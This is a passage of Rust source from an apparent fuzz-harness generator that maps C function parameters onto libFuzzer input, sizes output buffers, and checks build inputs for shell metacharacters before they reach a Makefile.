fn file_path_array_param(param: &CParameter) -> Option<CParamEmission> {
    let canonical = canonical_c_type(&param.c_type);
    let stars = canonical
        .split_whitespace()
        .filter(|token| *token == "*")
        .count();
    if stars != 2 {
        return None;
    }
    let wide = canonical.split_whitespace().any(|token| token == "wchar_t");
    let narrow = canonical.split_whitespace().any(|token| token == "char");
    if !wide && !narrow {
        return None;
    }

    let name = &param.name;
    let ty = emit_c_type(&param.c_type);
    let path = format!("_bhf_path_{name}");
    let made = format!("_bhf_path_made_{name}");
    let storage = format!("_bhf_paths_{name}");
    let decl = if wide {
        let wide_path = format!("_bhf_wpath_{name}");
        let index = format!("_bhf_wpath_i_{name}");
        format!(
            "char {path}[bhf_tempfile_path_len]; \
             const char *{made} = bhf_make_tempfile(Data, Size, {path}); \
             wchar_t {wide_path}[bhf_tempfile_path_len]; \
             size_t {index} = 0; \
             if ({made}) {{ \
                 while ({index} + 1 < bhf_tempfile_path_len && {path}[{index}]) {{ \
                     {wide_path}[{index}] = (wchar_t)(unsigned char){path}[{index}]; \
                     {index}++; \
                 }} \
             }} \
             {wide_path}[{index}] = 0; \
             const wchar_t *{storage}[2] = {{ {wide_path}, NULL }}; \
             {ty} {name} = ({ty}){storage}"
        )
    } else {
        format!(
            "char {path}[bhf_tempfile_path_len]; \
             const char *{made} = bhf_make_tempfile(Data, Size, {path}); \
             const char *{storage}[2] = {{ {made} ? {path} : \"\", NULL }}; \
             {ty} {name} = ({ty}){storage}"
        )
    };
    Some(CParamEmission {
        support: None,
        decl,
        arg: name.to_owned(),
        c_type: ty,
        free: Some(format!("if ({made}) unlink({path})")),
    })
}

fn pair_output_buffer_capacity(
    buffer: &CParameter,
    length: &CParameter,
    function_name: &str,
) -> (CParamEmission, CParamEmission) {
    let buf_type = emit_c_type(&buffer.c_type);
    let len_type = emit_c_type(&length.c_type);
    let buf_name = &buffer.name;
    let len_name = &length.name;
    let cap_name = format!("_bhf_cap_{buf_name}");

    let capacity = output_buffer_capacity_expression(function_name);
    let buf_decl = format!(
        "size_t {cap_name} = {capacity}; \
         {buf_type} {buf_name} = ({buf_type})malloc({cap_name} ? {cap_name} : 1)"
    );
    let buf_emission = CParamEmission {
        support: None,
        decl: buf_decl,
        arg: buf_name.to_owned(),
        c_type: buf_type,
        free: Some(format!("free({buf_name})")),
    };
    // Allocation failure must not leave a non-zero advertised capacity beside
    // NULL. Passing `(NULL, 65536)` turns ordinary memory pressure into a target
    // crash that the harness manufactured itself.
    let len_decl = format!("{len_type} {len_name} = ({len_type})({buf_name} ? {cap_name} : 0)");
    let len_emission = CParamEmission {
        support: None,
        decl: len_decl,
        arg: len_name.to_owned(),
        c_type: len_type,
        free: None,
    };
    (buf_emission, len_emission)
}

fn output_buffer_capacity_expression(function_name: &str) -> &'static str {
    let lower = function_name.to_ascii_lowercase();
    if lower.contains("decompress") || lower.contains("uncompress") || lower.contains("inflate") {
        // One-shot decompressors routinely expand tiny inputs by orders of
        // magnitude. A Size-relative output allocation rejects structurally
        // valid compressed seeds before their block loops run. One MiB matches
        // the bounded expert-harness convention used by OSS-Fuzz-style targets
        // without permitting decompression bombs to grow without limit.
        "1024 * 1024"
    } else {
        "Size < (1024 * 1024) ? Size + 65536 : (1024 * 1024 + 65536)"
    }
}

fn looks_like_reverse_input_length_buffer_pair(length: &CParameter, buffer: &CParameter) -> bool {
    looks_like_count_name(&length.name)
        && (looks_like_buffer_name(&buffer.name)
            || shared_parameter_stem(&length.name, &buffer.name))
}

fn looks_like_reverse_output_length_buffer_pair(
    length: &CParameter,
    buffer: &CParameter,
    function_name: &str,
) -> bool {
    looks_like_count_name(&length.name)
        && looks_like_output_producing_function(function_name)
        && (looks_outputish(&length.name)
            || looks_outputish(&buffer.name)
            || shared_parameter_stem(&length.name, &buffer.name))
}

fn shared_parameter_stem(left: &str, right: &str) -> bool {
    fn stems(name: &str) -> impl Iterator<Item = &str> {
        name.split('_').filter(|part| {
            !part.is_empty()
                && !matches!(
                    part.to_ascii_lowercase().as_str(),
                    "size" | "len" | "length" | "count" | "buffer" | "buf" | "data" | "ptr"
                )
        })
    }
    stems(left)
        .any(|left_stem| stems(right).any(|right_stem| left_stem.eq_ignore_ascii_case(right_stem)))
}

fn pair_input_length_buffer(
    length: &CParameter,
    buffer: &CParameter,
) -> (CParamEmission, CParamEmission) {
    let len_type = emit_c_type(&length.c_type);
    let buf_type = emit_c_type(&buffer.c_type);
    (
        CParamEmission {
            support: None,
            decl: format!("{len_type} {} = ({len_type})Size", length.name),
            arg: length.name.clone(),
            c_type: len_type,
            free: None,
        },
        CParamEmission {
            support: None,
            decl: format!("{buf_type} {} = ({buf_type})Data", buffer.name),
            arg: buffer.name.clone(),
            c_type: buf_type,
            free: None,
        },
    )
}

fn pair_output_length_buffer(
    length: &CParameter,
    buffer: &CParameter,
    function_name: &str,
) -> (CParamEmission, CParamEmission) {
    let len_type = emit_c_type(&length.c_type);
    let len_base = pointer_base(&len_type)
        .expect("caller checked length pointer")
        .to_owned();
    let buf_type = emit_c_type(&buffer.c_type);
    let cap_name = format!("_bhf_cap_{}", buffer.name);
    let len_storage = format!("_bhf_out_{}", length.name);
    let capacity = output_buffer_capacity_expression(function_name);
    let declaration = format!(
        "size_t {cap_name} = {capacity}; \
         {buf_type} {} = ({buf_type})malloc({cap_name} ? {cap_name} : 1); \
         {len_base} {len_storage} = ({len_base})({} ? {cap_name} : 0); \
         {len_base} *{} = &{len_storage}",
        buffer.name, buffer.name, length.name
    );
    (
        CParamEmission {
            support: None,
            decl: declaration,
            arg: length.name.clone(),
            c_type: len_type,
            free: None,
        },
        CParamEmission {
            support: None,
            decl: String::new(),
            arg: buffer.name.clone(),
            c_type: buf_type,
            free: Some(format!("free({})", buffer.name)),
        },
    )
}

fn looks_like_output_capacity_pair(
    buffer: &CParameter,
    length: &CParameter,
    function_name: &str,
) -> bool {
    // An output-shaped buffer name says nothing about the integer after it:
    // `put_at(dst, offset, size)` and `encode(out, flags)` bound `offset` and
    // `flags` to the capacity, so every write started at the end of the buffer.
    (looks_like_count_name(&length.name)
        && (looks_outputish(&buffer.name) || looks_outputish(&length.name)))
        // Public headers often omit parameter names. The parser then gives us
        // `arg1`/`arg2`, so name-only evidence disappears precisely for APIs like
        // `archive_read_data(struct archive *, void *, size_t)`. Decoding that
        // writable buffer and capacity independently can pass a 64 KiB length
        // with a one-byte allocation and manufacture a harness-side ASan crash.
        // Restrict the structural fallback to strongly output-producing API
        // names; a generic unnamed `(void *, size_t)` can just as easily be an
        // input buffer and must not be rewritten as output.
        || (is_synthetic_param_name(&buffer.name)
            && is_synthetic_param_name(&length.name)
            && looks_like_output_producing_function(function_name))
}

fn is_synthetic_param_name(name: &str) -> bool {
    // Sequence emission scopes every name (`_bhf_step5_arg1`), so inspect the
    // final component as well as the direct-harness spelling (`arg1` or
    // `_bhf_arg1`).
    let leaf = name.rsplit('_').next().unwrap_or(name);
    let mut stem = leaf.trim_start_matches('_');
    if let Some(rest) = stem.strip_prefix("bhf_") {
        stem = rest;
    }
    stem.strip_prefix("arg")
        .is_some_and(|digits| !digits.is_empty() && digits.bytes().all(|b| b.is_ascii_digit()))
}

/// Name evidence that `length` holds the size or capacity of the `buffer` it
/// follows: a count-shaped name ([`looks_like_count_name`]), or two names the
/// parser synthesized for a header that omits them.
fn length_name_fits_buffer(buffer: &CParameter, length: &CParameter) -> bool {
    looks_like_count_name(&length.name)
        || (is_synthetic_param_name(&buffer.name) && is_synthetic_param_name(&length.name))
}

fn looks_like_output_producing_function(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    lower == "read"
        || lower.starts_with("read_")
        || lower.contains("_read_")
        || lower.ends_with("_read")
        || lower.starts_with("fread")
        || lower.starts_with("pread")
        || lower.contains("recv")
        || lower.contains("receive")
        || lower.contains("decode")
        || lower.contains("decompress")
        || lower.contains("uncompress")
        || lower.contains("inflate")
        || lower.contains("extract")
}

fn looks_like_explicit_binary_pointer(c_type: &str) -> bool {
    let compact = c_type
        .to_ascii_lowercase()
        .split_whitespace()
        .collect::<String>();
    compact.contains("void*")
        || compact.contains("uint8_t*")
        || compact.contains("int8_t*")
        || compact.contains("unsignedchar*")
        || compact.contains("std::byte*")
}

pub(crate) fn looks_like_in_memory_input_function(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    lower.contains("memory")
        || lower.contains("_mem_")
        || lower.ends_with("_mem")
        || lower.contains("buffer")
        || lower.ends_with("_bytes")
        || lower.contains("write_data")
        || lower.contains("send_data")
}

fn is_nullable_memory_metadata_param(param: &CParameter) -> bool {
    let c_type = canonical_c_type(&param.c_type).to_ascii_lowercase();
    let is_const_char_pointer =
        c_type.contains('*') && (c_type.contains("const char") || c_type.contains("char const"));
    if !is_const_char_pointer {
        return false;
    }
    let name = param.name.to_ascii_lowercase();
    matches!(
        name.as_str(),
        "url"
            | "uri"
            | "base_url"
            | "base_uri"
            | "document_url"
            | "document_uri"
            | "encoding"
            | "charset"
            | "character_encoding"
    )
}

fn looks_outputish(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    lower.contains("out")
        || lower.contains("output")
        || lower.contains("dest")
        || lower.contains("dst")
}

/// An untrusted INPUT buffer paired with a length POINTER (`mz_uncompress2`'s
/// `const unsigned char *pSource, mz_ulong *pSource_len`). Like
/// [`pair_buffer_length`] but the length is passed by pointer: bind `*length` to
/// the buffer's actual size (`Size`) instead of fuzzing it, so the callee never
/// reads past the buffer (a spurious heap-buffer-overflow otherwise).
fn pair_input_buffer_length_pointer(
    buffer: &CParameter,
    length: &CParameter,
) -> (CParamEmission, CParamEmission) {
    let buf_type = emit_c_type(&buffer.c_type);
    let buf_name = &buffer.name;
    let len_type = emit_c_type(&length.c_type);
    let len_base = pointer_base(&len_type)
        .expect("caller checked length pointer")
        .to_owned();
    let len_name = &length.name;
    let len_storage = format!("_bhf_in_{len_name}");
    if is_const_pointer_type(&canonical_c_type(&buffer.c_type)) {
        let buf_emission = CParamEmission {
            support: None,
            decl: format!("{buf_type} {buf_name} = ({buf_type})Data"),
            arg: buf_name.to_owned(),
            c_type: buf_type,
            free: None,
        };
        let len_emission = CParamEmission {
            support: None,
            decl: format!(
                "{len_base} {len_storage} = ({len_base})Size; {len_base} *{len_name} = &{len_storage}"
            ),
            arg: len_name.to_owned(),
            c_type: len_type,
            free: None,
        };
        return (buf_emission, len_emission);
    }

    let cap_name = format!("_bhf_cap_{buf_name}");
    let buf_emission = CParamEmission {
        support: None,
        decl: format!(
            "size_t {cap_name} = Size <= (1024 * 1024) ? (size_t)Size : (1024 * 1024); \
             {buf_type} {buf_name} = ({buf_type})malloc({cap_name} ? {cap_name} : 1); \
             if ({buf_name} && {cap_name}) memcpy({buf_name}, Data, {cap_name})"
        ),
        arg: buf_name.to_owned(),
        c_type: buf_type,
        free: Some(format!("free({buf_name})")),
    };
    let len_emission = CParamEmission {
        support: None,
        decl: format!(
            "{len_base} {len_storage} = ({len_base})({buf_name} ? {cap_name} : 0); {len_base} *{len_name} = &{len_storage}"
        ),
        arg: len_name.to_owned(),
        c_type: len_type,
        free: None,
    };
    (buf_emission, len_emission)
}

/// Whether two adjacent parameters are the `[begin, end)` bounds of ONE buffer.
///
/// Requires identical const byte-pointer spellings — a pair that brackets a
/// buffer is always the same type at both ends — plus an end-sentinel name on
/// the second. Name evidence is required because `(const char *a, const char *b)`
/// is just as often two unrelated strings (`strcmp`).
fn is_begin_end_pointer_pair(begin: &CParameter, end: &CParameter) -> bool {
    let begin_type = emit_c_type(&begin.c_type);
    let end_type = emit_c_type(&end.c_type);
    if begin_type != end_type || !is_const_byte_pointer_spelling(&begin_type) {
        return false;
    }
    let end_name = end.name.trim().to_ascii_lowercase();
    let is_end_sentinel = matches!(
        end_name.as_str(),
        "end" | "endptr" | "end_ptr" | "e" | "limit" | "last" | "stop" | "tail" | "finish"
    ) || end_name.ends_with("_end")
        || end_name.ends_with("end");
    let begin_name = begin.name.trim().to_ascii_lowercase();
    let is_begin = matches!(
        begin_name.as_str(),
        "ptr" | "p" | "s" | "start" | "begin" | "buf" | "buffer" | "data" | "cur" | "first"
    ) || begin_name.ends_with("_start")
        || begin_name.ends_with("_begin")
        || begin_name.ends_with("ptr");
    is_end_sentinel && is_begin
}

/// `const char *` / `const unsigned char *` / `const uint8_t *` and friends.
fn is_const_byte_pointer_spelling(spelling: &str) -> bool {
    let normalized = spelling.split_whitespace().collect::<Vec<_>>().join(" ");
    matches!(
        normalized.as_str(),
        "const char *"
            | "const unsigned char *"
            | "const signed char *"
            | "const uint8_t *"
            | "const int8_t *"
            | "const void *"
    )
}

/// Bind both ends of a `[begin, end)` pair to the single libFuzzer span, so the
/// callee's walk stays inside one live allocation.
fn pair_begin_end_span(begin: &CParameter, end: &CParameter) -> (CParamEmission, CParamEmission) {
    let ty = emit_c_type(&begin.c_type);
    let begin_name = &begin.name;
    let end_name = &end.name;
    (
        CParamEmission {
            support: None,
            decl: format!("{ty} {begin_name} = ({ty})Data"),
            arg: begin_name.clone(),
            c_type: ty.clone(),
            free: None,
        },
        CParamEmission {
            support: None,
            decl: format!("{ty} {end_name} = ({ty})Data + Size"),
            arg: end_name.clone(),
            c_type: ty,
            free: None,
        },
    )
}

fn pair_output_buffer_length(
    buffer: &CParameter,
    length: &CParameter,
    function_name: &str,
) -> (CParamEmission, CParamEmission) {
    let buf_type = emit_c_type(&buffer.c_type);
    let len_type = emit_c_type(&length.c_type);
    let len_base = pointer_base(&len_type)
        .expect("caller checked length pointer")
        .to_owned();
    let buf_name = &buffer.name;
    let len_name = &length.name;
    let cap_name = format!("_bhf_cap_{buf_name}");
    let len_storage = format!("_bhf_out_{len_name}");

    let capacity = output_buffer_capacity_expression(function_name);
    let buf_decl = format!(
        "size_t {cap_name} = {capacity}; \
         {buf_type} {buf_name} = ({buf_type})malloc({cap_name} ? {cap_name} : 1)"
    );
    let buf_emission = CParamEmission {
        support: None,
        decl: buf_decl,
        arg: buf_name.to_owned(),
        c_type: buf_type,
        free: Some(format!("free({buf_name})")),
    };
    let len_decl = format!(
        "{len_base} {len_storage} = ({len_base})({buf_name} ? {cap_name} : 0); {len_base} *{len_name} = &{len_storage}"
    );
    let len_emission = CParamEmission {
        support: None,
        decl: len_decl,
        arg: len_name.to_owned(),
        c_type: len_type,
        free: None,
    };
    (buf_emission, len_emission)
}

/// Refuse untrusted build inputs (flags, source paths, include dirs)
/// containing shell/make metacharacters before they reach the
/// Makefile template — these would otherwise be command injection at
/// `make` time. `target_includes` are validated too because a header
/// name with an embedded quote could break out of the `#include "..."`
/// line in the generated harness source.
fn validate_c_build_inputs(args: &GenerateCDirectArgs) -> Result<(), HarnessGenError> {
    use crate::build_safety::{
        ensure_all_build_paths_safe, ensure_all_compile_flags_safe, ensure_build_path_safe,
        make_path,
    };
    // Flags are recipe-only, so one that is safe once single-quoted is allowed.
    // Paths and include names may carry spaces, parentheses, apostrophes and ampersands —
    // the Makefile double-quotes them, and a C string literal holds them — but
    // no character that quoting cannot contain.
    ensure_all_compile_flags_safe(args.compile_flags.iter().map(String::as_str))?;
    ensure_all_build_paths_safe(
        "include name",
        args.target_includes.iter().map(String::as_str),
    )?;
    for dir in &args.target_includes_dirs {
        ensure_build_path_safe("include dir", &make_path(dir))?;
    }
    for src in &args.target_sources {
        ensure_build_path_safe("source path", &make_path(src))?;
    }
    ensure_build_path_safe("runtime include", &make_path(&args.c_runtime_include))?;
    Ok(())
}

fn validate_c_sequence_build_inputs(args: &GenerateCSequenceArgs) -> Result<(), HarnessGenError> {
    use crate::build_safety::{
        ensure_all_build_paths_safe, ensure_all_compile_flags_safe, ensure_build_path_safe,
        make_path,
    };
    // Flags are recipe-only, so one that is safe once single-quoted is allowed.
    // Paths and include names may carry spaces, parentheses, apostrophes and ampersands —
    // the Makefile double-quotes them, and a C string literal holds them — but
    // no character that quoting cannot contain.
    ensure_all_compile_flags_safe(args.compile_flags.iter().map(String::as_str))?;
    ensure_all_build_paths_safe(
        "include name",
        args.target_includes.iter().map(String::as_str),
    )?;
    for dir in &args.target_includes_dirs {
        ensure_build_path_safe("include dir", &make_path(dir))?;
    }
    for src in &args.target_sources {
        ensure_build_path_safe("source path", &make_path(src))?;
    }
    ensure_build_path_safe("runtime include", &make_path(&args.c_runtime_include))?;
    Ok(())
}

/// Bind WebP's interleaved decode-into output geometry to the encoded image.
///
/// The family has a stable five-argument contract:
/// `(encoded, encoded_size, output, output_capacity, output_stride)`. Its public
/// `WebPGetInfo` sibling returns the two dimensions needed to derive the final
/// three arguments. Keeping this as a narrow declaration-shaped recipe avoids
/// guessing that an arbitrary `stride` parameter is pixel geometry.
fn bind_webp_interleaved_output_geometry(
    target_name: &str,
    source_params: &[CParameter],
    registry: &TypeRegistry,
    emissions: &mut [CParamEmission],
) {
    let bytes_per_pixel = match target_name {
        "WebPDecodeRGBInto" | "WebPDecodeBGRInto" => 3,
        "WebPDecodeRGBAInto" | "WebPDecodeARGBInto" | "WebPDecodeBGRAInto" => 4,
        _ => return,
    };
    if source_params.len() != 5
        || emissions.len() != 5
        || !is_raw_buffer_param(&source_params[0].c_type, registry)
        || !(is_length_param(&source_params[1].c_type)
            || registry_resolves_to_length(&source_params[1].c_type, registry))
        || !is_output_buffer_param(&source_params[2].c_type, registry)
        || !(is_length_param(&source_params[3].c_type)
            || registry_resolves_to_length(&source_params[3].c_type, registry))
        || source_params[4].c_type.contains('*')
        || !matches!(
            registry.resolve(&source_params[4].c_type),
            TypeShape::Scalar(_)
        )
    {
        return;
    }

    let input = emissions[0].arg.clone();
    let input_size = emissions[1].arg.clone();
    let output = emissions[2].arg.clone();
    let output_type = emissions[2].c_type.clone();
    let capacity = emissions[3].arg.clone();
    let capacity_type = emissions[3].c_type.clone();
    let stride = emissions[4].arg.clone();
    let stride_type = emissions[4].c_type.clone();

    emissions[2].decl = format!(
        "int _bhf_image_width = 0; int _bhf_image_height = 0; \
         int _bhf_image_geometry_valid = WebPGetInfo({input}, {input_size}, \
             &_bhf_image_width, &_bhf_image_height) && \
             _bhf_image_width > 0 && _bhf_image_height > 0 && \
             _bhf_image_width <= 4096 && _bhf_image_height <= 4096; \
         size_t _bhf_image_stride = 0; size_t _bhf_image_capacity = 0; \
         if (_bhf_image_geometry_valid) {{ \
             _bhf_image_stride = (size_t)_bhf_image_width * {bytes_per_pixel}u; \
             if ((size_t)_bhf_image_height <= (16u << 20) / _bhf_image_stride) \
                 _bhf_image_capacity = _bhf_image_stride * (size_t)_bhf_image_height; \
             else _bhf_image_geometry_valid = 0; \
         }} \
         size_t _bhf_generic_capacity = Size < (1024 * 1024) ? \
             Size + 65536 : (1024 * 1024 + 65536); \
         size_t _bhf_output_capacity = _bhf_image_geometry_valid ? \
             _bhf_image_capacity : _bhf_generic_capacity; \
         {output_type} {output} = ({output_type})malloc(\
             _bhf_output_capacity ? _bhf_output_capacity : 1)"
    );
    emissions[3].decl = format!(
        "{capacity_type} {capacity} = ({capacity_type})(\
         {output} ? _bhf_output_capacity : 0)"
    );
    emissions[4].decl = format!(
        "{stride_type} {stride} = _bhf_image_geometry_valid ? \
         ({stride_type})_bhf_image_stride : ({stride_type})bhf_i32(&Cur)"
    );
}

fn build_c_context(args: &GenerateCDirectArgs) -> Result<CTemplateContext, HarnessGenError> {
    validate_c_build_inputs(args)?;
    let SplitCompileContext {
        compile_flags,
        link_flags,
        c_compiler,
        c_compiler_family,
        build_context_provenance,
        build_context_dropped,
    } = split_c_compile_context(&args.compile_flags);
    let registry = TypeRegistry::from_defs(args.type_defs.iter());
    // A byte-stream decoder is driven one byte at a time: the first parameter is
    // the untrusted byte (the loop variable), and only parameters 2..N are
    // decoded/backed.
    let byte_stream = is_c_byte_stream_decoder(&args.target.name, &args.params);
    let decoder_params: &[CParameter] = if byte_stream {
        &args.params[1..]
    } else {
        &args.params
    };
    let header_complete = header_complete_aggregate_spellings(&args.type_defs);
    // #468: NUL-terminate a const input buffer only when the function exposes a
    // NUL-terminated-mode enum flag (checked over the FULL param list).
    let nul_terminate = function_selects_nul_terminated_mode(&args.params, &args.type_defs);
    // HDF-6 D4: when the HDF-5 environment model requests fuzz-driven callbacks AND
    // is present (so `_bhf_env_next_u32` is emitted), drive any synthesized callback
    // trampoline's return from the fuzz input for the duration of the decoder pass.
    // The guard restores the prior (default-off) state on drop, so an ordinary
    // target's emission is byte-for-byte unchanged.
    let _fuzz_cb_guard = crate::c_decoders::scoped_fuzz_driven_callbacks(
        args.environment
            .as_ref()
            .is_some_and(|env| env.fuzz_driven_callbacks),
    );
    // A parameter named like one of the harness's own locals (`Data`, `Size`,
    // `Cur`) gets a local of its own; the trace below keeps its declared name.
    let local_params: Vec<CParameter> = normalized_c_params(decoder_params)
        .into_iter()
        .map(|param| CParameter {
            name: crate::arg_trace::harness_local_name(&param.name),
            c_type: param.c_type,
        })
        .collect();
    let mut params = build_param_decoders(
        &local_params,
        &registry,
        &args.lifecycle,
        Some(&header_complete),
        nul_terminate,
        args.target.variadic,
        args.decoder_limits,
        &args.target.name,
        args.force,
    )?;

    // Some decode-into APIs expose an output pointer, its capacity, and row
    // stride as three separate parameters even though all three are derived
    // from dimensions in the encoded input. Independent fuzz scalars make a
    // coherent output surface vanishingly rare. For the declaration-stable
    // WebP interleaved family, use its public metadata probe to derive bounded
    // geometry exactly as a maintained caller does. This is deliberately
    // signature- and symbol-gated; planar YUV needs a different multi-plane
    // allocation model and remains on the generic decoder.
    bind_webp_interleaved_output_geometry(&args.target.name, &local_params, &registry, &mut params);

    // Strip storage/calling-convention/decoration noise off the return type so a
    // `<type> R = ...` result capture is valid (`__vectorcall`, `SIMDJSON_INLINE`).
    let return_type = crate::c_decoders::strip_type_decoration(args.return_type.trim());
    let return_type_present = !return_type.is_empty() && !c_return_is_void(&return_type);
    // A destructor-only lifecycle on an aggregate out-parameter means the
    // callee constructs the object on success (POSIX regcomp/regfree is the
    // canonical contract). The scratch decoder names these objects `_bhf_out_*`.
    // Release them only after a conventional zero-success status so malformed
    // inputs never send an unconstructed object to its destructor.
    if return_type_present && c_type_is_status_int(&return_type) {
        for (source_param, emission) in decoder_params.iter().zip(params.iter_mut()) {
            if emission.free.is_some() || !emission.arg.starts_with("&_bhf_out_") {
                continue;
            }
            let Some(base) = registry.pointer_base_spelling(&source_param.c_type) else {
                continue;
            };
            let key = crate::c_decoders::normalize_handle_key(base.trim());
            let Some(delete) = args
                .lifecycle
                .iter()
                .find(|entry| {
                    entry.init.is_none()
                        && !entry.init_returns_handle
                        && crate::c_decoders::normalize_handle_key(&entry.handle_type) == key
                })
                .and_then(|entry| entry.delete.as_deref())
            else {
                continue;
            };
            emission.free = Some(format!("if (R == 0) {delete}({})", emission.arg));
        }
    }
    // §26.4: a target whose RESULT type is an incomplete (forward-declared,
    // body-less) struct/union returned BY VALUE cannot be harnessed — the
    // generated `<IncompleteType> R = target(...);` is rejected with "variable has
    // incomplete type" (stb `stb_cfg` aka `struct stb_cfg_st`, `stb_threadqueue`).
    // Skip it cleanly with a precise reason rather than emitting an uncompilable
    // harness. A POINTER result is fine (pointers to incomplete types are legal),
    // as is a type the registry never modeled (it may be complete in a header we
    // did not parse) — `resolves_to_incomplete_aggregate` returns None for both.
    if return_type_present {
        if let Some(incomplete) = registry.resolves_to_incomplete_aggregate(&return_type) {
            return Err(HarnessGenError::UnsupportedParamType(format!(
                "target '{}' returns the incomplete type '{}' by value (forward-declared, no \
                 full definition visible in the harness translation unit); a result variable of \
                 that type cannot be declared, so the target is skipped",
                args.target.name, incomplete
            )));
        }
    }
    let passthrough_libfuzzer_entrypoint = args.target.name == "LLVMFuzzerTestOneInput";

    // A drive loop only makes sense when the target returns a handle (`R`); the
    // destroy is folded into the `if (R)` block, so the separate result_cleanup
    // is dropped to avoid destroying the handle twice (or destroying a NULL).
    let drive_plan = return_type_present
        .then_some(args.drive_plan.as_ref())
        .flatten();
    let drive_steps: Vec<CDriveStepEmission> = drive_plan
        .map(|plan| {
            plan.steps
                .iter()
                .map(|s| CDriveStepEmission {
                    name: s.name.clone(),
                    breaks_on_null: s.breaks_on_null,
                })
                .collect()
        })
        .unwrap_or_default();
    let drive_destroy = drive_plan.and_then(|plan| plan.destroy.clone());

    // Campaign #10/#sds: a target returning a lifecycle handle must release the
    // live return value. For a self-returning builder (`sdscatlen(sds s, ...)`)
    // this also suppresses the stale consumed-param free; for a constructor
    // (`sdsnewlen(...) -> sds`) there is no handle param to suppress, but dropping
    // `R` still leaks every successful input. Only fire when the returned handle
    // has a KNOWN destructor in the lifecycle table (so a borrowing return like
    // strchr's interior pointer — which is never a lifecycle handle — is never
    // invalid-freed), and not when a drive loop already destroys `R`.
    let handle_return_cleanup: Option<String> =
        if return_type_present && drive_plan.is_none() && !return_type.contains('*') {
            let bare_ret = crate::c_decoders::normalize_handle_key(return_type.trim());
            args.lifecycle
                .iter()
                .find(|e| {
                    e.init_returns_handle
                        && e.delete.is_some()
                        && crate::c_decoders::normalize_handle_key(&e.handle_type) == bare_ret
                })
                .and_then(|entry| {
                    // Suppress the (now-stale) free of every consumed param of
                    // the returned handle type; the live handle is `R`, freed
                    // below. Constructors have no same-handle param, but still
                    // own the returned handle.
                    let mut saw_same_handle_param = false;
                    let mut suppressed_consumed_param_free = false;
                    for p in params.iter_mut() {
                        if crate::c_decoders::normalize_handle_key(p.c_type.trim()) == bare_ret {
                            saw_same_handle_param = true;
                            if p.free.is_some() {
                                p.free = None;
                                suppressed_consumed_param_free = true;
                            }
                        }
                    }
                    (!saw_same_handle_param || suppressed_consumed_param_free)
                        .then(|| entry.delete.as_deref().map(|d| format!("if (R) {d}(R)")))
                        .flatten()
                })
        } else {
            None
        };

    let result_cleanup = if drive_plan.is_some() {
        None
    } else if handle_return_cleanup.is_some() {
        handle_return_cleanup
    } else {
        args.result_cleanup.clone()
    };

    // When the target's header is INCLUDED (not forward-declared), a callback
    // param's support re-`typedef`s the callback type the header already
    // declares — a redefinition conflict if the signatures differ. Drop our
    // typedef and use the header's (the trampoline assignment is cast, so a
    // signature mismatch still compiles).
    let params: Vec<CParamEmission> = if args.target_declared_in_header {
        params
            .into_iter()
            .map(strip_redundant_callback_typedef)
            .collect()
    } else {
        params
    };
    let trace = c_trace_plan(
        "p",
        "target",
        usize::from(byte_stream),
        decoder_params,
        &params,
        &registry,
    );
    let arg_layout = crate::arg_layout::ArgLayout::new(
        "c",
        if byte_stream { "byte_stream" } else { "direct" },
        trace.layout.clone(),
    )
    .with_buffer_len_dimension(trace.buffer_len_dimension);

    Ok(CTemplateContext {
        arg_layout,
        harness_id: args.harness_id.clone(),
        qualified_target_name: args.target.name.clone(),
        target_includes: target_include::target_includes(
            C_DRIVER,
            &args.target_includes,
            &args.source_path,
            &args.target_includes_dirs,
        )?,
        target_includes_dirs: recipe_paths(&args.target_includes_dirs),
        target_sources: recipe_paths(&args.target_sources),
        compile_flags,
        link_flags,
        build_context_provenance,
        build_context_dropped,
        c_compiler,
        c_compiler_family,
        c_runtime_include: crate::build_safety::recipe_path(&crate::build_safety::make_path(
            &args.c_runtime_include,
        )),
        emit_forward_declaration: !args.target_declared_in_header,
        forward_tags: tag_declarations(
            params
                .iter()
                .map(|param| param.c_type.as_str())
                .chain([return_type.as_str()]),
        ),
        params_decode: trace.decode,
        params_after: trace.after,
        params,
        variadic: args.target.variadic,
        calling_convention: if args.target_declared_in_header {
            DeclaredConvention::default()
        } else {
            declared_conventions(
                &args.source_path,
                &args.target_includes,
                &args.target_includes_dirs,
            )
            .remove(&args.target.name)
            .unwrap_or_default()
        },
        return_type: if return_type_present {
            return_type
        } else {
            "void".to_owned()
        },
        return_type_present,
        result_cleanup,
        passthrough_libfuzzer_entrypoint,
        byte_stream,
        drive_steps,
        drive_destroy,
        drive_cap: DRIVE_LOOP_CAP,
        environment: args.environment.clone(),
    })
}

/// A byte-stream decoder: a `parse`/`decode`-named function whose FIRST parameter
/// is a single untrusted byte scalar (`uint8_t`/`unsigned char`/`char`) that the
/// real driver feeds one byte at a time from a stream (PX4 st24_decode,
/// sumd_decode). Such a function cannot be exercised by a single fuzzed call —
/// the deeper protocol states are only reached after a sequence of bytes — so the
/// harness must replay the whole fuzz input through it byte-by-byte.
fn is_c_byte_stream_decoder(name: &str, params: &[CParameter]) -> bool {
    let Some(first) = params.first() else {
        return false;
    };
    let t = first
        .c_type
        .to_ascii_lowercase()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    if t.contains('*') || t.contains('&') {
        return false;
    }
    let t = t.trim_start_matches("const ").trim();
    let is_byte = matches!(
        t,
        "uint8_t" | "int8_t" | "unsigned char" | "signed char" | "char" | "u8" | "std::uint8_t"
    );
    let lower = name.to_ascii_lowercase();
    let parser = [
        "parse",
        "decode",
        "consume",
        "feed",
        "push_byte",
        "rx",
        "scan",
    ]
    .iter()
    .any(|kw| lower.contains(kw));
    is_byte && parser
}

fn build_c_sequence_context(
    args: &GenerateCSequenceArgs,
) -> Result<CSequenceTemplateContext, HarnessGenError> {
    let mut context = build_c_sequence_context_untraced(args)?;
    if context.emit_forward_declaration {
        let conventions = declared_conventions(
            &args.source_path,
            &args.target_includes,
            &args.target_includes_dirs,
        );
        let steps = context
            .init_step
            .iter_mut()
            .chain(&mut context.op_steps)
            .chain(&mut context.mined_protocol_declarations)
            .chain(&mut context.end_step);
        for step in steps {
            if let Some(convention) = conventions.get(&step.name) {
                step.calling_convention = convention.clone();
            }
        }
    }
    apply_sequence_traces(
        &mut context,
        &TypeRegistry::from_defs(args.type_defs.iter()),
    );
    Ok(context)
}

fn build_c_sequence_context_untraced(
    args: &GenerateCSequenceArgs,
) -> Result<CSequenceTemplateContext, HarnessGenError> {
    validate_c_sequence_build_inputs(args)?;
